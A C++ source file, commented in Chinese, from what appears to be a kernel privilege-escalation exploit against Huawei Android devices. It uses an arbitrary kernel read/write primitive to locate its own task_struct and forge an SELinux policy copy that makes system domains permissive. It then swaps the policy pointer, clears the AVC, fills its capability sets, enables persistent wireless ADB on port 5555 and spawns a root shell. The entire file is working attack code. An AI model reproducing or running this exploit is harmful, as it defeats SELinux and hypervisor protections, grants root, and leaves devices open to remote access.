#include <cerrno>
#include <array>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <csignal>
#include <sys/syscall.h>
#include <unistd.h>
#include "../const.h"
#include "../prim/prim.h"
#include "const.h"
#include "permissive_types.h"
#include <linux/prctl.h>
#include <sys/prctl.h>
#include "misc.h"
#include "../tools.h"
#include "../prim2/prim2.h"
#include "../poc/pocmodes.h"
#include "../mgr/rootmgr.h"

namespace {
// ebitmap 节点固定 64 字节：next(8) + maps[6](48) + startbit(8，含 4 字节 padding)。
constexpr unsigned long kBitmapNodeBits = 6 * 64;
constexpr unsigned long kBitmapNodeBytes = 64;
// 副本从 base 起占 0x278 字节，节点区从 base+0x300 开始；栈底 +0x100 起的 0x700 字节未被使用。
constexpr unsigned long kBitmapNodeOffset = 0x300;
// 旧实现只验证过 12 个节点（写到 init_thread_union+0x700）；不扩大到未验证的更高栈区。
constexpr unsigned long kBitmapNodesCapacity = 12;

struct PermissiveBitmapNode {
    unsigned long startbit = 0;
    unsigned long maps[6] = {};
};

struct PermissiveBitmap {
    std::array<PermissiveBitmapNode, kBitmapNodesCapacity> nodes{};
    unsigned long count = 0;
    unsigned long highbit = 0;
};

// 只给白名单类型置位，同一 384 位块合并成一个节点；未列出的域不会进入 permissive_map。
constexpr PermissiveBitmap build_permissive_bitmap() {
    PermissiveBitmap out{};
    for (unsigned int type : SELINUX_PERMISSIVE_TYPES) {
        const unsigned long block_start = (type / kBitmapNodeBits) * kBitmapNodeBits;
        unsigned long index = 0;
        while (index < out.count && out.nodes[index].startbit < block_start) ++index;
        if (index == out.count || out.nodes[index].startbit != block_start) {
            for (unsigned long j = out.count; j > index; --j) out.nodes[j] = out.nodes[j - 1];
            out.nodes[index] = PermissiveBitmapNode{};
            out.nodes[index].startbit = block_start;
            ++out.count;
        }
        const unsigned long bit = type % kBitmapNodeBits;
        out.nodes[index].maps[bit / 64] |= 1UL << (bit % 64);
    }
    if (out.count) out.highbit = out.nodes[out.count - 1].startbit + kBitmapNodeBits;
    return out;
}

constexpr bool bitmap_has_type(const PermissiveBitmap& bitmap, unsigned int type) {
    for (unsigned long i = 0; i < bitmap.count; ++i) {
        const auto& node = bitmap.nodes[i];
        if (type >= node.startbit && type < node.startbit + kBitmapNodeBits) {
            const unsigned long bit = type - node.startbit;
            return (node.maps[bit / 64] >> (bit % 64)) & 1UL;
        }
    }
    return false;
}

constexpr bool all_permissive_types_valid() {
    for (unsigned int type : SELINUX_PERMISSIVE_TYPES) {
        if (type == 0 || type > SELINUX_POLICY_TYPE_NPRIM) return false;
    }
    return true;
}

constexpr PermissiveBitmap kPermissiveBitmap = build_permissive_bitmap();
static_assert(all_permissive_types_valid(), "白名单 type 值超出策略 nprim");
static_assert(kPermissiveBitmap.count > 0, "permissive_map 白名单不能为空");
static_assert(kPermissiveBitmap.count <= kBitmapNodesCapacity, "permissive_map 节点超出内核栈安全区");
static_assert(kBitmapNodesCapacity >= (SELINUX_POLICY_TYPE_NPRIM + kBitmapNodeBits - 1) / kBitmapNodeBits,
              "节点容量不足以覆盖策略全部 type");
static_assert(bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_SHELL), "shell 域必须在白名单内");
static_assert(bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_INIT), "init 域必须在白名单内");
static_assert(bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_ZYGOTE), "zygote 域必须在白名单内");
static_assert(bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_SYSTEM_SERVER), "system_server 域必须在白名单内");
static_assert(bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_INSTALLD), "installd 域必须在白名单内");
static_assert(!bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_UNTRUSTED_APP), "普通 App 域不得进入白名单");
static_assert(!bitmap_has_type(kPermissiveBitmap, SELINUX_TYPE_NETD), "netd 域不得进入白名单");
}  // namespace

void hack_selinux_then_root() {
    // 无法重载自定义 policy：policy受hypervisor保护，加载新策略会释放旧策略，触发hypervisor只读保护->panic
    // 但是华为有意留下后门：selinux_state.policy指针未受保护，所以复制原指针指向的内存，
    // 只把白名单域放进 permissive_map 后换指针。
    Print print("Parent");
    // 这里只校验策略版本；type 编号表绑定本机固件，同版本不同构建无法靠版本号识别。
    {
        FILE* f = fopen("/sys/fs/selinux/policyvers", "r");
        unsigned long policyvers = 0;
        const bool ok = f && fscanf(f, "%lu", &policyvers) == 1 && policyvers == SELINUX_POLICYVERS;
        if (f) fclose(f);
        if (!ok) {
            print("SELinux 策略版本不匹配，期望 ", SELINUX_POLICYVERS, "，实际 ", policyvers, "，中止");
            exit(1);
        }
    }
    // QEMU 是 root ，先降成普通用户
    if (!getenv("REAL")) {
        if (syscall(SYS_setuid, 1000) != 0) {
            print("降权失败：", strerror(errno));
            exit(1);
        }
        print("降权完成：uid = ", getuid());
    }

    //先把两个工作线程开出来，再给自己改名，否则新的线程继承 "glroot!!"
    xyao_step(1, 8, "触发漏洞 · 构造 Prim（-EDEADLK → 悬垂 waiter → 任意读写原语）");
    Prim::getInstance();
    if (prctl(PR_SET_NAME, PARENT_COMM) != 0) {
        print("改进程名失败");
        exit(1);
    }

    xyao_step(2, 8, "顺 task 链表找到自己的 task_struct");
    print("开始找自己的task_struct");
    unsigned long prev_list_head{}, comm{}, task{};
    read_comm_prev(INIT_TASK, comm, prev_list_head);
    for (int hop = 0; hop <= MAX_HOPS; ++hop) {
        if (!is_kptr(prev_list_head)) {
            print("节点不像内核指针=", ultohex(prev_list_head, true), " 停止");
            exit(1);
        }
        if (comm == PARENT_COMM_HEAD) {
            print("往回走 ",hop," 跳找到自己");
            break;
        }
        if (hop == MAX_HOPS) {
            print("走了 ", MAX_HOPS, " 跳还没找到自己，放弃");
            exit(1);
        }
        task = prev_list_head - OFF_TASKS;
        read_comm_prev(task, comm, prev_list_head);
    }

    //已设置全局变量parent_task，构建零寄生写原语
    std::vector<unsigned long> data;
    xyao_step(3, 8, "Prim2 构造（CAP、prot=0、pwrite 零寄生写原语）");
    Prim2::getInstance();
    print("开始破解SELinux");
    xyao_step(4, 8, "读取并编辑 SELinux policy 的 permissive 副本");
    print("读selinux_state->policy到内存");
    Prim2::getInstance().read_rt(LINK_SELINUX_STATE+104+slide, data, 1);
    unsigned long state_policy = data[0];
    if (!is_kptr(state_policy)) {
        print("selinux_state->policy不像内核指针 = ",ultohex(state_policy, true));
        exit(1);
    }
    data = {};
    Prim2::getInstance().read_rt(state_policy, data, 632/8);

    // 0 号 CPU idle 的 16KB 内核栈底，
    // 可写、永不释放、栈从高地址往下长所以那 0x700 字节没人用，正好放自定义策略
    // struct selinux_state {
    //     bool                       checkreqprot;         /*     0     1 */
    //     struct selinux_prot *      prot;                 /*     8     8 */
    //     bool                       policycap[7];         /*    16     7 */
    //     bool                       android_netlink_route; /*    23     1 */
    //     bool                       android_netlink_getneigh; /*    24     1 */
    //     struct page *              status_page;          /*    32     8 */
    //     struct mutex               status_lock;          /*    40    56 */
    //     struct selinux_avc *       avc;                  /*    96     8 */
    //     struct selinux_policy *    policy;               /*   104     8 */
    //     struct mutex               policy_mutex;         /*   112    56 */
    //     大小: 168
    // };
    // 新策略副本基址
    const unsigned long base_addr = LINK_INIT_THREAD_UNION + 0x100 + slide;
    // 节点链放在副本后面：副本 632B = 0x278，留到 +0x300 起
    const unsigned long node0 = base_addr + kBitmapNodeOffset;

    // 1) 改副本里的 permissive_map（只改 data[71]/data[72]，其余 77 个 qword 保持原始值）
    // 字段	相对 policy 偏移	对应 data[] 下标
    // permissive_map.node	            +0x238	data[71]
    // permissive_map.highbit (u32)	    +0x240	data[72] 低 32 位
    // permissive_map.protectable (u32)	+0x244	data[72] bit 32
    data[71] = node0;
    data[72] = (data[72] & 0xffffffff00000000UL) | (1UL << 32) | kPermissiveBitmap.highbit;
    {
        std::string ids;
        for (unsigned int type : SELINUX_PERMISSIVE_TYPES) {
            if (!ids.empty()) ids += ",";
            ids += std::to_string(type);
        }
        print("SELinux permissive 仅放行白名单域（count=", std::size(SELINUX_PERMISSIVE_TYPES),
              ", types=", ids, ", nodes=", kPermissiveBitmap.count, "），其余域保持 enforcing");
    }
    print("开始编辑新策略");
    for (int i = 0; i < 632 / 8; ++i) {
        Prim2::getInstance().write_rt(LINK_INIT_THREAD_UNION + 0x100 + i*8 + slide, data[i], true);
    }

    // 2) 只构造白名单命中的节点：maps 仅目标位为 1，next 串成链
    // ebitmap_node 结构 64 字节：
    // +0x00  next        (u64)
    // +0x08  maps[0..5]  (6 × u64 = 384 bit)
    // +0x38  startbit    (u32) + padding
    for (unsigned long i = 0; i < kPermissiveBitmap.count; ++i) {
        const auto& bitmap_node = kPermissiveBitmap.nodes[i];
        const unsigned long node = node0 + kBitmapNodeBytes * i;
        Prim2::getInstance().write_rt(node, (i + 1 < kPermissiveBitmap.count) ? (node + kBitmapNodeBytes) : 0, true); // next
        for (unsigned long k = 0; k < 6; ++k)
            Prim2::getInstance().write_rt(node + 8 * (k + 1), bitmap_node.maps[k], true);
        Prim2::getInstance().write_rt(node + 56, bitmap_node.startbit, true); // startbit
    }

    // 3) 最后才换指针：state->policy
    xyao_step(5, 8, "替换 selinux_state.policy 指针 + 清 AVC");
    print("换state->policy");
    Prim2::getInstance().write_rt(LINK_SELINUX_STATE + 104 + slide, base_addr, true);

    //其实之前清过一次，问题不大了，保险再清一次
    print("清零所有avc");
    // state->avc 在 +96
    // struct selinux_avc {
    //     unsigned int               avc_cache_threshold;  /*     0     4 */
    //     struct avc_cache           avc_cache;            /*     8 16400 */
    //     大小: 16408
    // };
    data = {};
    Prim2::getInstance().read_rt(LINK_SELINUX_STATE + 96 + slide, data, 1);
    if (is_kptr(data[0])) {
        for (int i = 0; i < 512; i++) {
            Prim2::getInstance().write_rt(data[0] + 8 + 8 * i, 0, true);
        }
    }
    else {
        print("avc字段不像内核指针：",ultohex(data[0], true)," 跳过");
    }

    // 补全 capabilities：
    xyao_step(6, 8, "补全 cred / capabilities");
    // setuid(0) 换的新 cred 仍是 adbd 血统：securebits=0x2f（bit0=SECBIT_NOROOT）->
    // exec 时 commoncap.c:720 root_privileged() 为假 ⇒ handle_privileged_root() 直接 return。
    // exec 时 handle_privileged_root() 算 pP' = cap_bset|cap_inheritable，pE'=pP' ⇒ 满 cap。
    data = {};
    Prim2::getInstance().read_rt(task + OFF_CRED, data, 1);   // 必须是 setuid 后的新 cred
    unsigned long mycred = data[0];
    if (!is_kptr(mycred)) {
        print("读 task+OFF_CRED (cred) 得 ", ultohex(mycred, true), " 不像内核指针 ⇒ 跳过 cred 修正");
    }
    else {
        //   +0x20 fsgid(4)|securebits(4) ← 0 清 SECBIT_NOROOT（8 字节对齐，不能单写 +0x24）
        Prim2::getInstance().write_rt(mycred + 0x20, 0);
        //   +0x28 cap_inheritable       ← 0
        Prim2::getInstance().write_rt(mycred + 0x28, 0);
        //   +0x40 cap_bset ← 0x1ffffffffff = (1<<41)-1，cap_bset ← 满
        Prim2::getInstance().write_rt(mycred + 0x40, 0x1ffffffffffUL);
        // root manager 在 exec 之前就要 chown/mount：securebits 已清，但 setuid(0) 当时因
        // SECBIT_NO_SETUID_FIXUP 保留了旧的 effective，permitted 仍为 0。这里直接补满，
        // 不依赖 exec 时的 cap 重算。
        if (getenv("XYAO_ROOT_MGR")) {
            Prim2::getInstance().write_rt(mycred + 0x30, 0x1ffffffffffUL);
            Prim2::getInstance().write_rt(mycred + 0x38, 0x1ffffffffffUL);
            print("root mgr: 补满 cap_permitted / cap_effective（exec 前）");
        }
    }
    //方便下次跑从SLOT = 0开始
    xyao_step(7, 8, "清零槽区 + 放锁收尾");
    print("清零槽区...");
    for (unsigned long addr = LINK_LOCK_START+slide; addr < LINK_LOCK_START+slide+(LINK_SLOT_MAX+1)*LINK_SLOT_SIZE; addr+=8) {
        Prim2::getInstance().write_rt(addr, 0, true);
    }
    SLOT = 0;
    //先放锁收尾再exec，不然内核可能读到悬垂waiter
    Prim::getInstance().cleanup_now();
    xyao_step(8, 8, "权限查验 / 持久 root shell");
    int root_mgr_rc = 0;
    // 管理器接入必须在 cleanup_leak() 之前：之后 kRW 原语已还原，无法再加载 ko。
    if (getenv("XYAO_ROOT_MGR")) root_mgr_rc = xyao_root_mgr_setup();
    if (getenv("XYAO_POC_CHECK") || getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR")) {
        if (!getenv("XYAO_KEEP_LEAK")) { Prim2::getInstance().cleanup_leak(); Prim2::getInstance().close_leak_fds(); }   // 默认把残留的内核写通道收尾；XYAO_KEEP_LEAK=1 跳过
        if (root_mgr_rc != 0) setenv("XYAO_ROOT_MGR_SETUP_FAILED", "1", 1);
        xyao_exec_self_verify();
    }
    //打开无线调试，下次跑poc可直接连自己。（su --daemon启动后被杀的兜底）
    //重点：只有adb有打开Perf事件权限
    print("永久打开无线调试");
    system("setprop persist.adb.tcp.port 5555");
    root_shell();
}
